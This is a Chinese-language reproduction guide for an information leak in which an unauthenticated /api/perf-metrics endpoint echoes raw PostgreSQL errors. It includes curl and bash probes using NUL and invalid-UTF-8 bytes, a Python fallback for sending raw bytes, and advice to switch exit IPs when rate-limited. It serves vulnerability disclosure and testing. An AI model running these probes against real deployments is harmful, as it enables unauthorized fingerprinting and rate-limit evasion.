# 未鉴权 perf-metrics 端点原样回显 PostgreSQL 原始错误与 SQLSTATE —— 可复现文档

## 1. 原理（为什么这条值得记）

New API 定制分支里 `/api/perf-metrics` 是**自写路由**，不是框架统一封装的 handler：
它既没有挂鉴权中间件，也**没有把数据库错误包成业务错误码**，而是把 driver 返回的
`err.Error()` 直接塞进 JSON 的 `message` 字段返回。

PostgreSQL 驱动的错误字符串天然带两段高价值信息：

- 错误语义（`invalid message format` / `invalid byte sequence for encoding "UTF8"`）
- 服务端 `SQLSTATE`（`08P01` 协议层错误 / `22021` 字符编码错误）

因此一次畸形输入就能同时拿到「后端是 PostgreSQL」「参数是以文本形态绑定下发」两个确定结论，
比靠响应头/报错页猜指纹干净得多；而且这类"直写 driver 错误"的实现通常是**整个 fork 的通病**，
在同类部署上可复用性高。

> 注意：本条**只**定级为信息泄露（low）。回显 PG 原始错误 ≠ SQL 注入。
> 在参数化（文本绑定）路径上引号加倍、`OR 1=1` 通常逐字节同长，需要另找真正的拼接点。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 目标根域可达；本机有 HTTP 代理时**必须**加 `--noproxy '*'`，否则拿到代理页结论全错 |
| 凭据 | 无。该端点未挂鉴权（匿名即可） |
| 节流 | 请求间隔 ≥2s；命中 `429 + Retry-After` 立即停手（New API 默认按 IP 20 次/20 分钟） |
| 版本指纹 | 响应头 `X-New-Api-Version`（本例 `2026.11.12-model-health-reset`），用于对照源码 |

## 3. 步骤

### 3.1 基线对照（必做，用来排除"整站 500"）

```bash
curl -sS --noproxy '*' -G 'https://<TARGET>/api/perf-metrics' \
  --data-urlencode 'model=<任一已知型号>' --data-urlencode 'hours=24'
```

判据：`HTTP 200`，body 形如

```json
{"data":{"model_name":"<型号>","series_schema":"<16位hex>",
         "summary":{"avg_latency_ms":1173016,"success_rate":44.24,"avg_tps":0},
         "series":[{"ts":...,"avg_ttft_ms":0,"avg_latency_ms":...,"success_rate":...,"avg_tps":0}]},
 "success":true}
```

基线 200 且带真实业务数据 → 端点匿名可用，后续 500 才是"由我的输入造成"。

### 3.2 NUL 字节探针（协议层，SQLSTATE 08P01）

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics?model=%00&hours=24'
```

判据：

```json
{"message":"ERROR: invalid message format (SQLSTATE 08P01)","success":false}
```

`08P01` 是 PostgreSQL 的 protocol_violation：参数里的 NUL 被当作字符串写给驱动，
libpq/驱动层解析消息时直接拒绝。**这一条就定性了后端是 PostgreSQL**。

### 3.3 非法 UTF-8 探针（编码层，SQLSTATE 22021，信息量最大）

```bash
curl -sS --noproxy '*' 'https://<TARGET>/api/perf-metrics?model=abc%FF&hours=24'
```

判据：

```json
{"message":"ERROR: invalid byte sequence for encoding \"UTF8\": 0xff (SQLSTATE 22021)","success":false}
```

一次拿到：数据库编码名 `UTF8`、非法字节值 `0xff`、SQLSTATE `22021`（character_not_in_repertoire）。
说明该参数**未经应用层转义/校验就进入绑定参数**。

### 3.4 多入参覆盖（证明不是单参数特例）

```bash
curl -sS --noproxy '*' -G 'https://<TARGET>/api/perf-metrics' \
  --data-urlencode 'model=<任一已知型号>' \
  --data-urlencode 'hours=24' \
  --data-urlencode 'group=<0xFF 字节>'
```

判据：响应与 3.3 文案**逐字相同** → `group` 参数同样绑定下发到 PG。
意义：可枚举该端点所有会被下发的入参，供后续按 PG 语义做定向构造。

### 3.5 一键复核

```bash
#!/usr/bin/env bash
# 用法: T=https://<TARGET> bash pg_err_echo.sh
T=${T:-https://<TARGET>}
C="curl -sS --noproxy * --max-time 15 -w \n'--- HTTP %{http_code} | %{size_download}B\n'"

echo "== [1] 基线"
$C -G "$T/api/perf-metrics" --data-urlencode 'model=<已知型号>' --data-urlencode 'hours=24' | tail -c 400
sleep 2
echo "== [2] NUL"
$C "$T/api/perf-metrics?model=%00&hours=24"
sleep 2
echo "== [3] 非法 UTF-8"
$C "$T/api/perf-metrics?model=abc%FF&hours=24"
sleep 2
echo "== [4] group 参数"
$C -G "$T/api/perf-metrics" --data-urlencode 'model=<已知型号>' --data-urlencode 'hours=24' --data-urlencode $'group=\xff'
```

判读：`[1]` 200 带业务数据 + `[2]` 含 `08P01` + `[3]`/`[4]` 含 `22021` 且文案一致 → 成立。

## 4. 判据汇总

| 观察 | 结论 |
|---|---|
| 基线 200 且含 `series` | 端点匿名可用（对照成立） |
| 500 + `SQLSTATE 08P01` | 后端 PostgreSQL，参数原样进协议层 |
| 500 + `SQLSTATE 22021` + `encoding "UTF8"` | 参数按文本绑定下发，无应用层编码校验 |
| 多个入参（model/group）回同一文案 | 回显面覆盖整个 handler 的入参集合 |
| message 字段结构与业务错误同格式 | 定制路由直写 driver 错误，未做脱敏 |

## 5. 失败时的常见原因

1. **拿到代理页 / 非目标页面** → 本机 HTTP 代理未绕过，重试加 `--noproxy '*'`。
2. **`%00` 被 curl 或前置 nginx 拦成 400** → 改用 Python 发原始字节：
   `python3 -c "import requests;print(requests.get('https://<TARGET>/api/perf-metrics',params={'model':b'\x00','hours':24}).text)"`。
3. **`%FF` 变成 `%EF%BF%BD`** → 中间层做了 URL 解码再编码，改用 POST/原始套接字直发字节。
4. **返回 401/403** → 该实例已修（挂了鉴权）或换了框架统一错误封装；本条不成立。
5. **返回 500 但 message 是业务话术（"系统繁忙"等）** → 已做错误脱敏，只算正常错误处理，不计本条。
6. **429 + Retry-After** → 限速，停手换出口或等退避。
7. **打出了 `08P01` 就断言注入** → 误判。参数化路径上继续测引号类探针通常逐字节同长，需另找拼接点/`ORDER BY`/`LIKE` 面。

## 6. 采集落盘建议

- `results.jsonl`：每行 `{seq, url, status, bytes, body_sha256, contains_sqlstate}`
- `body_*.bin` / `hdr_*.txt`：原始响应体与响应头（保留二进制，勿用文本编辑器打开）
- 记录出口 IP 与时间戳，便于复现时排除出口侧干扰